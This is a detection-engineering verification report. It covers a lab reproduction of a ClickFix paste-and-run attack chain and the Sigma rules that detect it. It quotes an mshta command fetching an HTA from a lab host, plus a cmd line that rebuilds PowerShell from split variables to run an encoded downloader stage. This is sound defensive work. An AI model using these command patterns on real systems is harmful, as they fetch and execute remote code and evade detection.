# Verification scenarios: clickfix-runmru-execution

## Scope

The verified victim was **win10inv** (VM 120, Windows 10 build 19045) at
`192.168.1.70`. The benign payload host and sink was **kali** at
`192.168.4.50:8080`.

Every IP destination used by this verification was lab-internal. Traffic was
confined to the lab networks `192.168.1.0/24` and `192.168.4.0/24`; no public
address was contacted. The name `clickfix-stage3.lab` was a lab-only DNS probe
and returned Sysmon status `9003` rather than a usable remote address.

This verification covers durable execution behavior after a ClickFix lure has
convinced a user to paste a command. It does not attempt to detect the web page,
instructions, clipboard action, or social-engineering text itself.

## ClickFix use cases considered

- A lure asks a user to open the Windows Run dialog, paste a downloader or
  interpreter command, and press Enter. The durable provenance artifact is a
  command-like value under `Explorer\RunMRU`, regardless of whether the hive is
  `HKU\.DEFAULT` or `HKU\<SID>`.
- `mshta.exe` retrieves an HTA and the HTA delegates execution to a command or
  script interpreter.
- A command shell reconstructs PowerShell from split environment-variable
  fragments and invokes an encoded command that retrieves and evaluates a
  later stage.
- Endpoint network and DNS telemetry supports the execution chain, but is not
  required by the three authored Sigma rules.

## Representative flow verified

One run was performed from `2026-12-10T12:38:52Z` through
`2026-12-10T12:39:07Z`. The operator placed only benign verification content on
kali: `verify.hta`, a staged PowerShell response, and HTTP sink endpoints. The
operator then used the Proxmox guest agent to run
`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile
-ExecutionPolicy Bypass -File C:\lab\victim-run.ps1` as SYSTEM on win10inv.
That trigger script modeled the paste-and-run action by writing the RunMRU
values and starting mshta with the same command.

| Step | Observed execution or artifact | ATT&CK mapping |
| --- | --- | --- |
| 1 | The trigger stored `mshta http://192.168.4.50:8080/verify.hta\1` in `HKU\.DEFAULT\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU\a`, then set `MRUList` to `a`. Sysmon EID 13 recorded both writes. | T1204.002 — User Execution / malicious-paste step (track mapping) |
| 2 | `mshta.exe` started with `http://192.168.4.50:8080/verify.hta`, connected to `192.168.4.50:8080`, and created an Internet-cache copy of `verify.hta`. | T1218.005 — MSHTA |
| 3 | mshta spawned `cmd.exe /c set x=pow&& set y=ershell&& call %x%%y% ... -EncodedCommand ...`. Sysmon rendered doubled percent signs in the child's own `CommandLine`, while its descendants' `ParentCommandLine` and Security 4688 showed the effective single-percent form. | T1218.005 — MSHTA; T1059.001 — PowerShell |
| 4 | cmd spawned `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ...`. PowerShell EID 4104 decoded the script: it wrote marker 1, computed a host/user-derived identifier, requested `/stage2?id=...`, and invoked the response. | T1059.001 — PowerShell |
| 5 | The returned benign stage wrote marker 2, queried `clickfix-stage3.lab`, and called the lab `/done?id=...` sink. Sysmon EID 3 recorded two PowerShell connections to `192.168.4.50:8080`; EID 22 recorded the DNS query. | T1059.001 — PowerShell |

## What each rule verifies

- `registry_set_clickfix_runmru_download.yml` is the primary, novel coverage.
  It alerts on a RunMRU value containing a downloader, interpreter, URL, or
  related execution token without binding to a particular user hive.
- `proc_creation_mshta_spawns_shell.yml` hunts for the abnormal mshta-to-shell
  or mshta-to-script-interpreter lineage.
- `proc_creation_runmru_split_var_encoded_powershell.yml` hunts for the
  split-variable `CALL` pattern combined with `EncodedCommand`. Its event alone
  does not prove Run-dialog origin; the RunMRU rule supplies that dimension.

The generic `mshta.exe` plus HTTP(S) URL form is already represented upstream
by SigmaHQ rules matching the `proc_creation_win_mshta_http_*` family on
master. It is listed for adopt-and-measure in `verification.json`; a parallel
generic local rule was deliberately not authored.

## Lab-capability gaps and limits

- NSM is not available in the .21 lab: there is no Zeek or Suricata telemetry.
  Network evidence here is endpoint-only Sysmon EID 3 and EID 22. The raw-IP
  HTA destination and host-specific URLs are visible in endpoint telemetry,
  but an mshta MSIE/Trident User-Agent is not present in the EVTX-derived JSON
  and was not verified. Any Zeek/Suricata rule for those network features is
  future work and is not testable against this evidence.
- The run was triggered through the Proxmox guest agent. Consequently, the
  outer parent of mshta in the collected process events was the PowerShell
  trigger (`C:\lab\victim-run.ps1`), not `explorer.exe` as expected for a real
  interactive Run-dialog launch. The inner `mshta -> cmd -> powershell` chain
  is faithful. The independent EID 13 records establish the RunMRU provenance
  artifact, but because the lab trigger wrote it programmatically, those
  records do not prove that a human actually pasted or pressed Enter.
- Execution was under `NT AUTHORITY\SYSTEM`, so the RunMRU path was
  `HKU\.DEFAULT`. A real interactive user's value normally appears under
  `HKU\<SID>`. The registry rule intentionally matches only the stable
  `\Explorer\RunMRU` suffix.
- This was one positive execution and not a false-positive corpus evaluation.
  All precision assessments are provisional until the audit gate measures the
  rules against clean telemetry.

## Future scenarios

- Repeat through an actual interactive desktop and Run dialog to capture the
  expected `explorer.exe` outer lineage and an `HKU\<SID>` RunMRU value.
- Exercise different RunMRU value letters and case variants, and benign
  administrator paste-and-run workflows, to measure registry-rule precision.
- Test direct mshta-to-PowerShell and mshta-to-script-host variants, plus
  different variable names and PowerShell encoded-option abbreviations, to
  characterize recall gaps rather than broadening the rule without evidence.
- Adopt and measure the upstream SigmaHQ generic mshta HTTP(S) rules instead of
  maintaining duplicate local coverage.
- Add packet capture, Zeek, or Suricata in a future capable lab and validate
  User-Agent, raw-IP HTA, and URI-pattern detections against actual NSM data.
